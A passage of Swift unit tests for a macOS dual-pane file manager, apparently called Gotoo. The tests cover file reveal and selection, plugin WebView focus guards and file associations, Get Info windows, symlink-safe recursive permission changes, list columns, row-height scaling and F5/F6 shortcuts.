        controller.revealFileInMiddlePane(at: savedFile1)
        await controller.waitForPendingDirectoryLoads()

        #expect(state.tabs.count == tabCountBefore)
        #expect(state.activePane?.currentURL.standardizedFileURL.resolvingSymlinksInPath().path == dirB.resolvingSymlinksInPath().path)
        let selectedNames1 = state.activePane?.selectedEntries.map(\.name) ?? []
        #expect(selectedNames1 == ["伯虎十二月.md"])

        // 2. Same-directory reveal force-refreshes dirB in place and selects newly saved file without opening a tab
        let savedFile2 = dirB.appendingPathComponent("伯虎十二月 (2).md")
        try Data("# 伯虎十二月 (2)\n".utf8).write(to: savedFile2)

        controller.revealFileInMiddlePane(at: savedFile2)
        await controller.waitForPendingDirectoryLoads()

        #expect(state.tabs.count == tabCountBefore)
        #expect(state.activePane?.entries.contains(where: { $0.name == "伯虎十二月 (2).md" }) == true)
        let selectedNames2 = state.activePane?.selectedEntries.map(\.name) ?? []
        #expect(selectedNames2 == ["伯虎十二月 (2).md"])
    }

    @MainActor
    @Test("MainWindowController preserves reveal pending selection when external reload interrupts in-flight load")
    func mainWindowRevealPreservesSelectionAcrossInterruptingReload() async throws {
        let state = AppState.shared
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let file1 = dir.appendingPathComponent("first.md")
        let file2 = dir.appendingPathComponent("second.md")
        try Data("# first\n".utf8).write(to: file1)

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
        }
        controller.bootstrap()
        controller.revealFileInMiddlePane(at: file1)
        await controller.waitForPendingDirectoryLoads()
        #expect(state.activePane?.selectedEntries.map(\.name) == ["first.md"])

        try Data("# second\n".utf8).write(to: file2)
        let paneID = try #require(state.activePane?.id)
        controller.revealFileInMiddlePane(at: file2)
        // 模拟 DirectoryWatcher 在揭露加载尚未完成时立即触发无 selection 的外部重载
        controller.reloadPane(paneID)
        await controller.waitForPendingDirectoryLoads()

        #expect(state.activePane?.selectedEntries.map(\.name) == ["second.md"])
    }

    @MainActor
    @Test("Plugin WebView focus blocks destructive file menu actions, ignores hidden hosts, restores focus on tab switch, and restores .plugin layout")
    func pluginWebViewMenuGuardFocusRestoreAndLayoutPersistence() throws {
        let state = AppState.shared
        let origPluginSettings = state.settings.pluginSystem
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            state.updateSettings { $0.pluginSystem = origPluginSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
            PluginManager.shared.reloadAll()
        }

        state.updateSettings {
            $0.pluginSystem.enabled = true
            $0.pluginSystem.disabledPluginIDs = []
        }
        PluginManager.shared.reloadAll()

        let calcPlugin = try #require(PluginManager.shared.plugin(id: "com.gotoo.calculator"))

        // 1. isResponderInsideVisiblePluginWebView respects host & ancestor hidden state
        let host = PluginWebViewHost(plugin: calcPlugin, hostContext: nil, frame: NSRect(x: 0, y: 0, width: 320, height: 480))
        defer { host.teardown() }
        let wrapper = NSView(frame: NSRect(x: 0, y: 0, width: 320, height: 480))
        wrapper.addSubview(host)
        #expect(AppDelegate.isResponderInsideVisiblePluginWebView(host.webView) == true)
        host.isHidden = true
        #expect(AppDelegate.isResponderInsideVisiblePluginWebView(host.webView) == false)
        host.isHidden = false
        wrapper.isHidden = true
        #expect(AppDelegate.isResponderInsideVisiblePluginWebView(host.webView) == false)
        wrapper.isHidden = false

        // 2. AppDelegate.validateMenuItem blocks middle-pane destructive file ops when plugin WebView is focused
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let sampleFile = dir.appendingPathComponent("important.txt")
        try Data("keep".utf8).write(to: sampleFile)
        let sampleEntry = FileService.makeEntry(for: sampleFile)
        let tab = state.addTab(url: dir)
        state.updatePane(id: tab.panes[0].id) { pane in
            pane.entries = [sampleEntry]
            pane.selection = [sampleEntry.url]
            pane.resolvedSelectedEntries = [sampleEntry]
        }

        let delegate = AppDelegate()
        let mainMenu = delegate.buildMainMenuForTesting()
        let editMenu = try #require(mainMenu.items[safe: 2]?.submenu)
        let trashItem = try #require(editMenu.items.first { $0.keyEquivalent == "\u{8}" && $0.keyEquivalentModifierMask == [.command] })
        let deleteDirectItem = try #require(editMenu.items.first { $0.keyEquivalent == "\u{8}" && $0.keyEquivalentModifierMask == [.command, .option] })
        let duplicateItem = try #require(editMenu.items.first { $0.keyEquivalent == "b" && $0.keyEquivalentModifierMask == [.command, .option] })
        let copyItem = try #require(editMenu.items.first { $0.keyEquivalent == "c" && $0.keyEquivalentModifierMask == [.command] })
        let cutItem = try #require(editMenu.items.first { $0.keyEquivalent == "x" && $0.keyEquivalentModifierMask == [.command] })
        let pasteItem = try #require(editMenu.items.first { $0.keyEquivalent == "v" && $0.keyEquivalentModifierMask == [.command] })
        let selectAllItem = try #require(editMenu.items.first { $0.keyEquivalent == "a" && $0.keyEquivalentModifierMask == [.command] })
        let undoItem = try #require(editMenu.items.first { $0.keyEquivalent == "z" && $0.keyEquivalentModifierMask == [.command] })
        let quickFilterItem = try #require(editMenu.items.first { $0.keyEquivalent == "/" && $0.keyEquivalentModifierMask == [] })

        // With visible plugin WebView focused: destructive file ops blocked, text editing ops enabled, quickFilter blocked
        delegate.firstResponderOverrideForTesting = host.webView
        #expect(delegate.validateMenuItem(trashItem) == false)
        #expect(delegate.validateMenuItem(deleteDirectItem) == false)
        #expect(delegate.validateMenuItem(duplicateItem) == false)
        #expect(delegate.validateMenuItem(quickFilterItem) == false)
        #expect(delegate.validateMenuItem(copyItem) == true)
        #expect(delegate.validateMenuItem(cutItem) == true)
        #expect(delegate.validateMenuItem(pasteItem) == true)
        #expect(delegate.validateMenuItem(selectAllItem) == true)
        #expect(delegate.validateMenuItem(undoItem) == true)

        // With plugin host hidden: no longer treated as focused plugin WebView, so middle-pane moveToTrash works again
        host.isHidden = true
        #expect(delegate.validateMenuItem(trashItem) == true)
        host.isHidden = false
        delegate.firstResponderOverrideForTesting = nil

        // 3. Restoring a workspace window layout with rightPanelMode == .plugin preserves .plugin without downgrading to .preview
        let freshController = MainWindowController()
        freshController.previewPanel.disableLiveQuickLookView = true
        defer {
            freshController.terminalPanel.terminateSession()
            freshController.window?.orderOut(nil)
        }
        let savedPluginLayout = WorkspaceWindowLayout(
            windowFrame: nil,
            showSidebar: true,
            sidebarWidth: Double(DesignTokens.sidebarDefaultWidth),
            sidebarCompactRail: false,
            showPreview: true,
            previewWidth: Double(DesignTokens.previewDefaultWidth),
            rightPanelMode: .plugin,
            showStash: false,
            activeTabIndex: 0
        )
        freshController.applyWorkspaceWindowLayout(savedPluginLayout)
        #expect(freshController.rightPanelContainer.mode == .plugin)
        #expect(freshController.rightPanelContainer.activePluginID == "com.gotoo.calculator")

        // 4. Clicking Inspector toolbar button from .plugin clears firstResponder off hidden PluginWebViewHost
        freshController.window?.makeKeyAndOrderFront(nil)
        let activeWebHost = try #require(freshController.rightPanelContainer.activePluginWebViewHost)
        freshController.window?.makeFirstResponder(activeWebHost.webView)
        freshController.toolbarView.previewButtonForTesting.onClick?()
        #expect(freshController.rightPanelContainer.mode == .preview)
        if let responderAfter = freshController.window?.firstResponder as? NSView {
            #expect(AppDelegate.isResponderInsideVisiblePluginWebView(responderAfter) == false)
            #expect(responderAfter !== activeWebHost.webView)
        }
    }

    @MainActor
    @Test("MainWindowController routes fileAssociations on select without stealing focus, restores inspector on leave, respects manual mode and terminal")
    func mainWindowFileAssociationAutoOpenRestoreAndGuards() async throws {
        let state = AppState.shared
        let origPluginSettings = state.settings.pluginSystem
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0

        let workspaceRoot = URL(fileURLWithPath: "/tmp/gotoo-file-assoc-host-\(UUID().uuidString)", isDirectory: true)
        let fm = FileManager.default
        try fm.createDirectory(at: workspaceRoot, withIntermediateDirectories: true)

        defer {
            state.updateSettings { $0.pluginSystem = origPluginSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
            PluginManager.shared.reloadAll()
            try? fm.removeItem(at: workspaceRoot)
        }

        // 构造本地开发关联插件（localDev 优先级高于 builtIn，合并 calc-doc-mode 前后均稳定命中）
        let devPluginDir = workspaceRoot.appendingPathComponent("dev-calc-assoc", isDirectory: true)
        let uiDir = devPluginDir.appendingPathComponent("ui", isDirectory: true)
        try fm.createDirectory(at: uiDir, withIntermediateDirectories: true)
        try Data("<!doctype html><html><body>assoc-ok</body></html>".utf8)
            .write(to: uiDir.appendingPathComponent("index.html"))
        let manifestDict: [String: Any] = [
            "schemaVersion": 1,
            "id": "com.gotoo.test.calcassoc",
            "name": "测试灵算",
            "version": "1.0.0",
            "kind": ["widget"],
            "slots": ["slot.rightPanel.tab"],
            "widget": [
                "entry": "ui/index.html",
                "tabTitle": "测试灵算",
                "symbolName": "plus.forwardslash.minus",
                "preferredMinWidth": 220,
            ],
            "permissions": [
                "theme.read",
                "workspace.read.metadata",
                "workspace.saveFile",
                "storage.local",
            ],
            "fileAssociations": [
                [
                    "suffixes": [".calc.md"],
                    "autoOpenOnSelect": true,
                    "displayName": "灵算计算表",
                ]
            ],
            "settingsSchema": [],
        ]
        let manifestData = try JSONSerialization.data(withJSONObject: manifestDict, options: [.prettyPrinted, .sortedKeys])
        try manifestData.write(to: devPluginDir.appendingPathComponent("manifest.json"))

        let docsDir = workspaceRoot.appendingPathComponent("docs", isDirectory: true)
        let subFolder = docsDir.appendingPathComponent("subfolder", isDirectory: true)
        try fm.createDirectory(at: subFolder, withIntermediateDirectories: true)
        let calcFile = docsDir.appendingPathComponent("伯虎十二月.calc.md")
        let plainMdFile = docsDir.appendingPathComponent("readme.md")
        let imageFile = docsDir.appendingPathComponent("photo.png")
        try Data("# 伯虎十二月\n477.5 * 2\n".utf8).write(to: calcFile)
        try Data("# Plain\n".utf8).write(to: plainMdFile)
        try Data("fake-png".utf8).write(to: imageFile)

        state.updateSettings {
            $0.pluginSystem.enabled = true
            $0.pluginSystem.disabledPluginIDs = []
            $0.pluginSystem.developerModeEnabled = true
            $0.pluginSystem.localDevPluginPaths = [devPluginDir.path]
        }
        PluginManager.shared.reloadAll()
        #expect(PluginManager.shared.pluginForFile(at: calcFile)?.id == "com.gotoo.test.calcassoc")

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
        }
        controller.bootstrap()
        controller.navigate(to: docsDir)
        await controller.waitForPendingDirectoryLoads()

        let paneID = try #require(state.activePane?.id)
        let calcEntry = FileService.makeEntry(for: calcFile)
        let plainMdEntry = FileService.makeEntry(for: plainMdFile)
        let imageEntry = FileService.makeEntry(for: imageFile)
        let folderEntry = FileService.makeEntry(for: subFolder)

        // 右栏可见且处于 .preview 模式
        let previewLayout = WorkspaceWindowLayout(
            windowFrame: nil,
            showSidebar: true,
            sidebarWidth: Double(DesignTokens.sidebarDefaultWidth),
            sidebarCompactRail: false,
            showPreview: true,
            previewWidth: Double(DesignTokens.previewDefaultWidth),
            rightPanelMode: .preview,
            showStash: false,
            activeTabIndex: 0
        )
        controller.applyWorkspaceWindowLayout(previewLayout)
        controller.window?.makeKeyAndOrderFront(nil)
        controller.focusActiveFileBrowserPane()
        let responderBeforeSelect = controller.window?.firstResponder

        // 1) 点选 .calc.md 自动切换至关联插件并推送文件内容，且严禁抢走中栏键盘焦点
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [calcEntry])
        #expect(controller.rightPanelContainer.mode == .plugin)
        #expect(controller.rightPanelContainer.activePluginID == "com.gotoo.test.calcassoc")
        #expect(controller.rightPanelAutoOpenedFromFileSelectionForTesting == true)
        await controller.waitForPendingFileAssociationLoadForTesting()
        let activeHost = try #require(controller.rightPanelContainer.activePluginWebViewHost)
        #expect((activeHost.bridgeHandler.currentOpenedFilePayload()?["fileName"] as? String) == "伯虎十二月.calc.md")
        #expect((activeHost.bridgeHandler.currentOpenedFilePayload()?["content"] as? String)?.contains("477.5 * 2") == true)
        if let responderAfter = controller.window?.firstResponder as? NSView {
            #expect(AppDelegate.isResponderInsideVisiblePluginWebView(responderAfter) == false)
        }
        if let responderBeforeSelect {
            #expect(controller.window?.firstResponder === responderBeforeSelect)
        }

        // 2) 离开关联文件（点选普通图片 / 普通 .md / 文件夹 / 清空选区）自动切回 .preview 检查器
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [imageEntry])
        #expect(controller.rightPanelContainer.mode == .preview)
        #expect(controller.rightPanelAutoOpenedFromFileSelectionForTesting == false)

        // 再次点选 .calc.md -> 点选普通 .md 自动切回 .preview
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [calcEntry])
        #expect(controller.rightPanelContainer.mode == .plugin)
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [plainMdEntry])
        #expect(controller.rightPanelContainer.mode == .preview)

        // 再次点选 .calc.md -> 点选目录自动切回 .preview
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [calcEntry])
        #expect(controller.rightPanelContainer.mode == .plugin)
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [folderEntry])
        #expect(controller.rightPanelContainer.mode == .preview)

        // 3) 手动打开插件后，点选普通文件不被自动切回检查器
        controller.openRightPanelPlugin(id: "com.gotoo.test.calcassoc")
        #expect(controller.rightPanelContainer.mode == .plugin)
        #expect(controller.rightPanelAutoOpenedFromFileSelectionForTesting == false)
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [imageEntry])
        #expect(controller.rightPanelContainer.mode == .plugin)
        #expect(controller.rightPanelAutoOpenedFromFileSelectionForTesting == false)

        // 手动模式下 revealFileInMiddlePane(at: calcFile) 不触发自动打开标记翻转
        controller.revealFileInMiddlePane(at: calcFile)
        await controller.waitForPendingDirectoryLoads()
        #expect(controller.rightPanelContainer.mode == .plugin)
        #expect(controller.rightPanelAutoOpenedFromFileSelectionForTesting == false)

        // 4) 自动打开后若用户手动从顶部工具栏切换或固定右栏插件，离开不再自动切回
        controller.togglePreview()
        #expect(controller.rightPanelContainer.mode == .preview)
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [calcEntry])
        #expect(controller.rightPanelAutoOpenedFromFileSelectionForTesting == true)
        controller.toolbarView.onSelectRightPlugin?("com.gotoo.test.calcassoc")
        #expect(controller.rightPanelAutoOpenedFromFileSelectionForTesting == false)
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [imageEntry])
        #expect(controller.rightPanelContainer.mode == .plugin)

        // 5) 处于 .terminal 模式时点选 .calc.md 绝不打断终端
        controller.openEmbeddedTerminal(in: docsDir, toggleIfAlreadyActive: false)
        #expect(controller.rightPanelContainer.mode == .terminal)
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [calcEntry])
        #expect(controller.rightPanelContainer.mode == .terminal)
        #expect(controller.rightPanelAutoOpenedFromFileSelectionForTesting == false)

        // 6) 右栏隐藏时点选 .calc.md 不强行弹出右栏
        let hiddenLayout = WorkspaceWindowLayout(
            windowFrame: nil,
            showSidebar: true,
            sidebarWidth: Double(DesignTokens.sidebarDefaultWidth),
            sidebarCompactRail: false,
            showPreview: false,
            previewWidth: Double(DesignTokens.previewDefaultWidth),
            rightPanelMode: .preview,
            showStash: false,
            activeTabIndex: 0
        )
        controller.applyWorkspaceWindowLayout(hiddenLayout)
        #expect(controller.rightPanelContainer.isHidden == true)
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [calcEntry])
        #expect(controller.rightPanelContainer.isHidden == true)
        #expect(controller.rightPanelContainer.mode == .preview)
    }

    @MainActor
    @Test("MainWindowController supports concurrent Get Info windows, cascades new windows, focuses existing, and cleans up on close")
    func concurrentGetInfoWindowsLifecycle() throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fileA = dir.appendingPathComponent("alpha.txt")
        let fileB = dir.appendingPathComponent("beta.txt")
        try Data("a".utf8).write(to: fileA)
        try Data("b".utf8).write(to: fileB)

        let entryA = FileService.makeEntry(for: fileA)
        let entryB = FileService.makeEntry(for: fileB)

        let controller = MainWindowController()
        defer {
            controller.window?.close()
        }

        controller.showInfoDialog(for: entryA)
        let winA = try #require(controller.currentFileInfoWindow)
        #expect(controller.openFileInfoWindowCount == 1)

        controller.showInfoDialog(for: entryB)
        let winB = try #require(controller.currentFileInfoWindow)
        #expect(controller.openFileInfoWindowCount == 2)
        #expect(winA !== winB)
        if let frameA = winA.window?.frame, let frameB = winB.window?.frame {
            #expect(frameA.origin != frameB.origin)
        }

        // Re-invoking for entryA focuses existing window instead of opening a third
        controller.showInfoDialog(for: entryA)
        #expect(controller.openFileInfoWindowCount == 2)

        winB.close()
        #expect(controller.openFileInfoWindowCount == 1)
        #expect(controller.currentFileInfoWindow === winA)

        winA.close()
        #expect(controller.openFileInfoWindowCount == 0)
        #expect(controller.currentFileInfoWindow == nil)
    }

    @Test("Recursive setPOSIXPermissions updates enclosed items and skips symlinks safely")
    func recursivePOSIXPermissionsSkipsSymlinks() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let targetFolder = dir.appendingPathComponent("folder", isDirectory: true)
        let nestedDir = targetFolder.appendingPathComponent("nested", isDirectory: true)
        try FileManager.default.createDirectory(at: nestedDir, withIntermediateDirectories: true)

        let innerFile = nestedDir.appendingPathComponent("script.sh")
        try Data("#!/bin/sh\n".utf8).write(to: innerFile)

        let outsideFile = dir.appendingPathComponent("outside.txt")
        try Data("outside".utf8).write(to: outsideFile)
        _ = FileService.setPOSIXPermissions(0o600, for: outsideFile)

        let symlinkURL = targetFolder.appendingPathComponent("escape-link.txt")
        try FileManager.default.createSymbolicLink(at: symlinkURL, withDestinationURL: outsideFile)

        let res = FileService.setPOSIXPermissions(0o755, for: targetFolder, recursive: true)
        if case .failure(let err) = res {
            Issue.record("Recursive setPOSIXPermissions failed: \(err.message)")
        }

        #expect(FileService.readPOSIXPermissions(for: targetFolder) == 0o755)
        #expect(FileService.readPOSIXPermissions(for: nestedDir) == 0o755)
        #expect(FileService.readPOSIXPermissions(for: innerFile) == 0o755)
        // Symlink target outside folder must remain untouched
        #expect(FileService.readPOSIXPermissions(for: outsideFile) == 0o600)
    }

    @MainActor
    @Test("hasHiddenExtension hides file extension in displayName and FileInfoWindowController disables controls for remote/archive entries")
    func hiddenExtensionAndInfoWindowControlStates() throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let file = dir.appendingPathComponent("report.pdf")
        try Data("pdf".utf8).write(to: file)

        let res = FileService.setHiddenExtension(true, for: file)
        if case .failure(let err) = res {
            Issue.record("setHiddenExtension failed: \(err.message)")
        }
        let hiddenEntry = FileService.makeEntry(for: file)
        #expect(hiddenEntry.hasHiddenExtension == true)
        #expect(hiddenEntry.displayName(showExtension: true) == "report")
        #expect(hiddenEntry.displayName(showExtension: false) == "report")

        let fileInfo = FileInfoWindowController(entry: hiddenEntry)
        defer { fileInfo.close() }
        #expect(fileInfo.isHideExtensionEnabled == true)
        #expect(fileInfo.isHideExtensionChecked == true)
        #expect(fileInfo.isApplyEnclosedEnabled == false)

        let folderEntry = FileService.makeEntry(for: dir)
        let folderInfo = FileInfoWindowController(entry: folderEntry)
        defer { folderInfo.close() }
        #expect(folderInfo.isApplyEnclosedEnabled == true)
        #expect(folderInfo.isOpenWithEnabled == false)
        #expect(folderInfo.isHideExtensionEnabled == false)

        let remoteEntry = FileEntry(
            url: URL(string: "sftp://example.com/report.pdf")!,
            name: "report.pdf",
            isDirectory: false,
            isRemote: true
        )
        let remoteInfo = FileInfoWindowController(entry: remoteEntry)
        defer { remoteInfo.close() }
        #expect(remoteInfo.isOpenWithEnabled == false)
        #expect(remoteInfo.isChangeAllEnabled == false)
        #expect(remoteInfo.isHideExtensionEnabled == false)
        #expect(remoteInfo.isApplyEnclosedEnabled == false)

        let archiveMember = FileEntry(
            url: ArchiveLocationURL.make(archiveURL: dir.appendingPathComponent("pack.zip"), internalPath: "inner.txt"),
            name: "inner.txt",
            isDirectory: false
        )
        let archiveInfo = FileInfoWindowController(entry: archiveMember)
        defer { archiveInfo.close() }
        #expect(archiveInfo.isOpenWithEnabled == false)
        #expect(archiveInfo.isChangeAllEnabled == false)
        #expect(archiveInfo.isHideExtensionEnabled == false)
        #expect(archiveInfo.isApplyEnclosedEnabled == false)
    }

    @MainActor
    @Test("FileListView supports optional tags and comments columns with lazy Finder comment loading")
    func fileListViewTagsAndCommentsColumns() async throws {
        _ = NSApplication.shared
        #expect(SortKey.tag.listColumnID == "tags")

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let file = dir.appendingPathComponent("notes.txt")
        try Data("hello".utf8).write(to: file)
        try FileService.writeFinderTagMetadata(names: ["Project", "Urgent"], colorIndices: ["Project": 2, "Urgent": 4], for: file)
        _ = FileService.writeFinderComment("Quarterly budget review", for: file)
        let entry = FileService.makeEntry(for: file)

        let prevCols = AppState.shared.settings.visibleListColumns
        let prevAutoClose = AppState.shared.settings.autoCloseListColumns
        defer {
            AppState.shared.updateSettings { s in
                s.visibleListColumns = prevCols
                s.autoCloseListColumns = prevAutoClose
            }
        }

        // Default columns omit tags and comments -> zero Finder comment reads
        AppState.shared.updateSettings { s in
            s.visibleListColumns = ["name", "size", "kind", "date"]
            s.autoCloseListColumns = false
        }
        let listView = FileListView(frame: NSRect(x: 0, y: 0, width: 1080, height: 320))
        listView.syncColumnsFromSettings()
        listView.setEntries([entry], sortKey: .name, ascending: true)
        listView.layoutSubtreeIfNeeded()
        #expect(listView.cachedFinderCommentCountForTesting == 0)

        // Enable tags and comments columns and verify cell rendering
        AppState.shared.updateSettings { s in
            s.visibleListColumns = ["name", "size", "kind", "date", "tags", "comments"]
            s.autoCloseListColumns = false
        }
        listView.syncColumnsFromSettings()
        listView.layoutSubtreeIfNeeded()

        func collectSubviews<T: NSView>(ofType type: T.Type, in root: NSView) -> [T] {
            var result: [T] = []
            if let matched = root as? T {
                result.append(matched)
            }
            for sub in root.subviews {
                result.append(contentsOf: collectSubviews(ofType: type, in: sub))
            }
            return result
        }

        guard let table = collectSubviews(ofType: NSTableView.self, in: listView).first else {
            Issue.record("Expected NSTableView inside FileListView")
            return
        }
        let tagsCol = try #require(table.tableColumns.first { $0.identifier.rawValue == "tags" })
        let commentsCol = try #require(table.tableColumns.first { $0.identifier.rawValue == "comments" })
        #expect(tagsCol.isHidden == false)
        #expect(commentsCol.isHidden == false)

        if let tagsCell = listView.tableView(table, viewFor: tagsCol, row: 0) {
            let texts = collectSubviews(ofType: NSTextField.self, in: tagsCell).map(\.stringValue)
            #expect(texts.contains("Project, Urgent"))
        } else {
            Issue.record("Expected tags cell view")
        }

        // Trigger async Finder comment loading, then await completion before asserting cell text
        _ = listView.tableView(table, viewFor: commentsCol, row: 0)
        await listView.waitForPendingFinderCommentsForTesting()

        if let commentsCell = listView.tableView(table, viewFor: commentsCol, row: 0) {
            let texts = collectSubviews(ofType: NSTextField.self, in: commentsCell).map(\.stringValue)
            #expect(texts.contains("Quarterly budget review"))
        } else {
            Issue.record("Expected comments cell view")
        }
        #expect(listView.cachedFinderCommentCountForTesting == 1)
    }

    @MainActor
    @Test("DesignTokens.scaledRowHeight returns exact base at 1.0 and ceil(base * scale) at 1.5 and 2.0")
    func designTokensScaledRowHeightFormula() {
        let prevScale = DesignTokens.activeTextScale
        defer { DesignTokens.configureTextScale(prevScale) }

        DesignTokens.configureTextScale(1.0)
        #expect(DesignTokens.scaledRowHeight(14) == 14)
        #expect(DesignTokens.scaledRowHeight(25) == 25)
        #expect(DesignTokens.scaledRowHeight(38) == 38)
        #expect(DesignTokens.scaledRowHeight(54) == 54)

        #expect(DesignTokens.scaledRowHeight(25, for: 1.5) == 38)
        #expect(DesignTokens.scaledRowHeight(36, for: 1.5) == 54)
        #expect(DesignTokens.scaledRowHeight(14, for: 1.5) == 21)
        #expect(DesignTokens.scaledRowHeight(25, for: 2.0) == 50)
        #expect(DesignTokens.scaledRowHeight(54, for: 2.0) == 108)

        DesignTokens.configureTextScale(1.5)
        #expect(DesignTokens.scaledRowHeight(25) == 38)
        #expect(DesignTokens.scaledRowHeight(40) == 60)

        DesignTokens.configureTextScale(2.0)
        #expect(DesignTokens.scaledRowHeight(38) == 76)
        #expect(DesignTokens.scaledRowHeight(46) == 92)
    }

    @MainActor
    @Test("DesignTokens.refreshFonts(in:) updates registered uniform tables and recalculates delegate-driven table heights")
    func refreshFontsUpdatesRegisteredAndDelegateTableRowHeights() {
        @MainActor
        final class VariableRowHeightDelegateSpy: NSObject, NSTableViewDataSource, NSTableViewDelegate {
            var heightQueryCount = 0
            var lastQueriedHeights: [Int: CGFloat] = [:]

            func numberOfRows(in tableView: NSTableView) -> Int {
                2
            }

            func tableView(_ tableView: NSTableView, heightOfRow row: Int) -> CGFloat {
                heightQueryCount += 1
                let height = DesignTokens.scaledRowHeight(row == 0 ? 24 : 44)
                lastQueriedHeights[row] = height
                return height
            }

            func tableView(_ tableView: NSTableView, viewFor tableColumn: NSTableColumn?, row: Int) -> NSView? {
                NSTableCellView(frame: .zero)
            }
        }

        let prevScale = DesignTokens.activeTextScale
        defer { DesignTokens.configureTextScale(prevScale) }

        DesignTokens.configureTextScale(1.0)

        let container = NSView(frame: NSRect(x: 0, y: 0, width: 320, height: 240))

        let uniformTable = NSTableView(frame: NSRect(x: 0, y: 0, width: 320, height: 120))
        uniformTable.addTableColumn(NSTableColumn(identifier: NSUserInterfaceItemIdentifier("col")))
        DesignTokens.configureScaledRowHeight(38, for: uniformTable)
        container.addSubview(uniformTable)

        #expect(DesignTokens.baseRowHeight(for: uniformTable) == 38)
        #expect(uniformTable.rowHeight == 38)

        let delegateTable = NSTableView(frame: NSRect(x: 0, y: 120, width: 320, height: 120))
        delegateTable.addTableColumn(NSTableColumn(identifier: NSUserInterfaceItemIdentifier("col")))
        let spy = VariableRowHeightDelegateSpy()
        delegateTable.dataSource = spy
        delegateTable.delegate = spy
        container.addSubview(delegateTable)
        delegateTable.reloadData()
        delegateTable.layoutSubtreeIfNeeded()

        #expect(spy.lastQueriedHeights[0] == 24)
        #expect(spy.lastQueriedHeights[1] == 44)

        spy.heightQueryCount = 0
        DesignTokens.configureTextScale(2.0)
        DesignTokens.refreshFonts(in: container)
        delegateTable.layoutSubtreeIfNeeded()

        #expect(uniformTable.rowHeight == 76)
        #expect(spy.heightQueryCount > 0)
        #expect(spy.lastQueriedHeights[0] == 48)
        #expect(spy.lastQueriedHeights[1] == 88)

        DesignTokens.configureTextScale(1.0)
        DesignTokens.refreshFonts(in: container)
        delegateTable.layoutSubtreeIfNeeded()

        #expect(uniformTable.rowHeight == 38)
        #expect(spy.lastQueriedHeights[0] == 24)
        #expect(spy.lastQueriedHeights[1] == 44)
    }

    @MainActor
    @Test("F5/F6 dual-pane shortcuts register conflict-free, parse in tooltips, bind menus, and gate keyDown interception")
    func dualPaneF5F6ShortcutsMenusTooltipsAndInterceptGating() throws {
        let prevPreset = AppState.shared.settings.shortcutPreset
        let prevCustom = AppState.shared.settings.customShortcuts
        defer {
            AppState.shared.updateSettings {
                $0.shortcutPreset = prevPreset
                $0.customShortcuts = prevCustom
            }
        }
        AppState.shared.updateSettings {
            $0.shortcutPreset = .gotooDefault
            $0.customShortcuts.removeAll()
        }

        // 1. Default F5/F6 bindings and conflict freedom across all presets
        let copyBinding = ShortcutRegistry.defaultBinding(for: .copyToOtherPane)
        let moveBinding = ShortcutRegistry.defaultBinding(for: .moveToOtherPane)
        #expect(copyBinding == KeyBinding(key: "\u{F708}", modifiers: []))
        #expect(moveBinding == KeyBinding(key: "\u{F709}", modifiers: []))
        #expect(copyBinding.displayString == "F5")
        #expect(moveBinding.displayString == "F6")

        for preset in ShortcutPreset.allCases {
            #expect(
                ShortcutRegistry.findConflict(
                    for: ShortcutRegistry.defaultBinding(for: .copyToOtherPane, preset: preset),
                    excluding: .copyToOtherPane,
                    preset: preset,
                    custom: [:]
                ) == nil
            )
            #expect(
                ShortcutRegistry.findConflict(
                    for: ShortcutRegistry.defaultBinding(for: .moveToOtherPane, preset: preset),
                    excluding: .moveToOtherPane,
                    preset: preset,
                    custom: [:]
                ) == nil
            )
        }

        // 2. Tooltip parsing for F1-F12, ⇥, and non-shortcut false-positive safety
        let f5Parsed = GotooTooltipController.parseTooltipLine("Copy to Other Pane (F5)")
        #expect(f5Parsed.label == "Copy to Other Pane" && f5Parsed.shortcut == "F5")
        let f6Parsed = GotooTooltipController.parseTooltipLine("Move to Other Pane (F6)")
        #expect(f6Parsed.label == "Move to Other Pane" && f6Parsed.shortcut == "F6")
        let f12Parsed = GotooTooltipController.parseTooltipLine("Inspect (F12)")
        #expect(f12Parsed.label == "Inspect" && f12Parsed.shortcut == "F12")
        let tabParsed = GotooTooltipController.parseTooltipLine("Switch Active Pane (⌃⇥)")
        #expect(tabParsed.label == "Switch Active Pane" && tabParsed.shortcut == "⌃⇥")
        let spaceF5 = GotooTooltipController.parseTooltipLine("Copy to Other Pane F5")
        #expect(spaceF5.label == "Copy to Other Pane" && spaceF5.shortcut == "F5")
        let nonShortcutUTF16 = GotooTooltipController.parseTooltipLine("Export (UTF16)")
